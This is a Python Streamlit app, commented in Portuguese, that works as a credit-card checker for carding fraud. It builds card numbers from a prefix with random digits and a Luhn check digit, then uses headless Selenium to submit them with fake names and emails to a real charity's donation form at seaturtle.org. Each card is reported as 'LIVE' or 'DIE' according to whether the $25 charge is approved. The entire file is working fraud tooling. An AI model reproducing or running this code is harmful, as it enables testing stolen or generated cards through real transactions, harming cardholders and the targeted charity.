import streamlit as st
import random
import time
import base64
from faker import Faker
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By

# Configuração
st.set_page_config(page_title="Checker REAL - SeaTurtle", page_icon="🐢", layout="wide")
fake = Faker('en_US')

st.title("🐢 Checker Real - Força Bruta no Botão")

# --- FUNÇÕES DE GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

def get_driver():
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.binary_location = "/usr/bin/chromium"
    service = Service("/usr/bin/chromedriver")
    return webdriver.Chrome(service=service, options=chrome_options)

# --- MOTOR DE CHECAGEM REAL ---
def checar_no_seaturtle(cc, mes, ano, cvv):
    driver = None
    try:
        driver = get_driver()
        driver.get("https://www.seaturtle.org/payform.shtml")
        time.sleep(4)
        
        # --- ETAPA 1: DADOS PESSOAIS E VALOR ---
        try:
            driver.find_element(By.NAME, "x_first_name").send_keys(fake.first_name())
            driver.find_element(By.NAME, "x_last_name").send_keys(fake.last_name())
            driver.find_element(By.NAME, "x_email").send_keys(fake.email())
            
            # Seleciona o valor ($25)
            radio_buttons = driver.find_elements(By.XPATH, "//input[@type='radio']")
            if radio_buttons:
                radio_buttons[0].click()
            
            # BUSCA AGRESSIVA PELO BOTÃO DE CONTINUAR
            # Procura por input submit, input image, ou qualquer botão
            botoes = driver.find_elements(By.XPATH, "//input[@type='submit'] | //input[@type='image'] | //button | //a[contains(text(), 'Continue')] | //a[contains(text(), 'Submit')]")
            
            if botoes:
                # Clica no último botão da página (geralmente o de enviar fica no final do form)
                botoes[-1].click()
            else:
                # Se não achar botão, tenta dar 'Enter' no campo de e-mail para submeter o form
                from selenium.webdriver.common.keys import Keys
                driver.find_element(By.NAME, "x_email").send_keys(Keys.ENTER)
                
        except Exception as e:
            return "ERRO", f"Erro na Etapa 1: {str(e)[:50]}", driver.get_screenshot_as_base64()

        # --- ETAPA 2: PÁGINA DE PAGAMENTO ---
        time.sleep(6) 
        
        try:
            # Na página do Authorize.net, os campos costumam ser estes:
            driver.find_element(By.NAME, "x_card_num").send_keys(cc)
            driver.find_element(By.NAME, "x_exp_date").send_keys(f"{mes}{ano[-2:]}")
            driver.find_element(By.NAME, "x_card_code").send_keys(cvv)
            
            # Clica no botão de pagar (agora na página do banco)
            botoes_pagamento = driver.find_elements(By.XPATH, "//input[@type='submit'] | //button[@type='submit']")
            if botoes_pagamento:
                botoes_pagamento[0].click()
        except Exception as e:
            return "ERRO", f"Erro na Etapa 2: {str(e)[:50]}", driver.get_screenshot_as_base64()

        # --- RESULTADO ---
        time.sleep(10) 
        resultado = driver.page_source.lower()
        
        if "approved" in resultado or "thank you" in resultado or "success" in resultado:
            return "LIVE", "Aprovado! Transação realizada.", None
        elif "declined" in resultado:
            return "DIE", "Recusado pelo banco.", None
        else:
            return "DIE", "Erro no processamento ou dados inválidos.", None

    except Exception as e:
        return "ERRO", str(e)[:100], None
    finally:
        if driver:
            driver.quit()

# --- INTERFACE ---
input_db = st.text_area("Matriz/Cartão:", placeholder="554473xxxxxxxxxx|07|2029|xxx")
if st.button("🚀 TESTAR AGORA"):
    if input_db:
        cc, m, a, c = processar_entrada(input_db)
        full = f"{cc}|{m}|{a}|{c}"
        
        with st.spinner("Robô navegando e preenchendo formulários..."):
            status, msg, print_tela = checar_no_seaturtle(cc, m, a, c)
        
        if status == "LIVE":
            st.success(f"[LIVE] {full} -> {msg}")
        elif status == "DIE":
            st.error(f"[DIE] {full} -> {msg}")
        else:
            st.warning(f"[ERRO] {full} -> {msg}")
            if print_tela:
                st.image(base64.b64decode(print_tela), caption="Diagnóstico Visual")
